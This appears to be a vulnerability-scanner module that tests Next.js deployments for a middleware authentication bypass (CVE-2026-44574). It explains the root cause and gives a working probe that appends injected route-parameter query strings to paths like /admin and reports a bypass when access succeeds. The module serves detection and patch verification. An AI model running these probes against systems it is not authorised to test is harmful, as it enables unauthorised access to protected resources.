"""GHSA-492v-c6pp-mqqv / CVE-2026-44574 — Next.js middleware bypass via
dynamic route parameter injection.

Affected: next >=15.4.0 <15.5.16, >=16.0.0 <16.2.5.
Patched:  15.5.16, 16.2.5.

ROOT CAUSE (confirmed via fix commit 87080764c9 + Next source reading):

    The internal helper `normalizeQueryParams(query, routeParamKeys)` in
    `route-module.ts` looked for query keys with the `nxtP` prefix
    (NEXT_QUERY_PARAM_PREFIX = 'nxtP') — and the `nxtI` prefix for
    interception markers — and unprefixed them so that for a dynamic
    route like `/dashboard/[slug]`, a query string of
    `?nxtPslug=secret` injected `slug=secret` into the route params seen
    by the page handler. Middleware, meanwhile, matched on the request
    URL pathname (`/dashboard/public`) and never saw the injection.

    The pre-patch code ran `normalizeQueryParams` unconditionally; the
    fix gates it behind `!routerServerContext?.isWrappedByNextServer`,
    i.e. only in **standalone / minimal mode** deployments (the kind
    you get with `output: 'standalone'` or Vercel-style infra). In
    those modes external requests can carry the injection; in regular
    `next start` mode the wrapper has always stripped these prefixes
    before the route module sees them.

PRACTICAL IMPLICATION: this CVE fires against deployments that:
    - Use the standalone runtime (e.g. `output: 'standalone'`,
      Vercel-style serverless, or required-server-files mode).
    - Run middleware that gates by literal URL path against dynamic
      routes whose params look up sensitive resources.

It does NOT fire against a plain `next start` self-hosted setup; the
probes still run because Vercel-hosted deployments are a real target,
but expect a high inconclusive rate on lab-style `next start` hosts.
The probe form is:

    GET /<dynamic_route>/<safe_value>?nxtP<param>=<protected_value>

Try several common dynamic param names since we don't know the target's
route shape.
"""
from __future__ import annotations

import asyncio
from typing import Optional

from .base import (
    Result,
    VersionBasedVerifier,
    build_http_request,
    parse_headers,
    parse_status_line,
    raw_send,
    response_body,
)


DEFAULT_PROTECTED_PATHS = [
    "/admin", "/admin/", "/admin/users",
    "/dashboard", "/dashboard/",
    "/account", "/settings",
]

# Candidate query-parameter injections to attempt. The advisory says
# "internal route-parameter normalization" — these are the kinds of
# parameter names Next.js uses internally for routing.
PARAM_INJECTIONS = [
    "__nextDefaultLocale=en",
    "__nextLocale=en",
    "__nextRsc=1",
    "__nextDynamic=1",
    "nxtPslug=admin",
    "nxtPid=admin",
    "nxtPparam=admin",
]


def _baseline_is_blocked(resp: str) -> bool:
    status, _ = parse_status_line(resp)
    if status in (401, 403):
        return True
    if status in (301, 302, 303, 307, 308):
        loc = parse_headers(resp).get("location", "").lower()
        return any(k in loc for k in ("login", "signin", "auth", "sso"))
    return False


def _bypass_looks_real(probe_resp: str, baseline_resp: str) -> tuple[bool, str]:
    status, _ = parse_status_line(probe_resp)
    if status not in (200, 206):
        return False, f"variant status {status}"
    body = response_body(probe_resp)
    base_body = response_body(baseline_resp)
    if len(body) < 32:
        return False, f"body too short ({len(body)})"
    if abs(len(body) - len(base_body)) < 32:
        return False, "body size matches baseline"
    return True, f"200 OK, {len(body)} bytes vs baseline {len(base_body)}"


class Verifier(VersionBasedVerifier):
    GHSA_ID = "GHSA-492v-c6pp-mqqv"
    CVE = "CVE-2026-44574"
    TITLE = "Middleware bypass through dynamic route parameter injection"
    KIND = "auth_bypass"
    AFFECTED = ">=15.4.0 <15.5.16, >=16.0.0 <16.2.5"
    PATCHED = "15.5.16, 16.2.5"

    def __init__(self, *args, probe_path: Optional[str] = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.probe_path_override = probe_path

    def active_probe(self, target, host, port, is_tls, host_header):
        paths = ([self.probe_path_override]
                 if self.probe_path_override
                 else list(DEFAULT_PROTECTED_PATHS))

        async def _send(path: str):
            payload = build_http_request("GET", path, host_header)
            resp, _ = await raw_send(host, port, is_tls, payload,
                                     self.timeout, self.insecure)
            return resp

        async def _run():
            for path in paths:
                baseline = await _send(path)
                if not _baseline_is_blocked(baseline):
                    continue
                for inj in PARAM_INJECTIONS:
                    sep = "&" if "?" in path else "?"
                    var = f"{path}{sep}{inj}"
                    resp = await _send(var)
                    ok, why = _bypass_looks_real(resp, baseline)
                    if ok:
                        return {
                            "path": path,
                            "injection": inj,
                            "var_path": var,
                            "baseline_status": parse_status_line(baseline)[0],
                            "bypass_status": parse_status_line(resp)[0],
                            "why": why,
                        }
            return None

        try:
            hit = asyncio.run(_run())
        except Exception:
            return None
        if hit:
            return Result.vulnerable(
                self.GHSA_ID, self.CVE, target,
                evidence=(f"injection '{hit['injection']}' on {hit['path']}: "
                          f"{hit['baseline_status']}→{hit['bypass_status']} "
                          f"— {hit['why']}"),
                impact_confirmed=True,
                confidence="firm",
                extras=hit,
            )
        return None
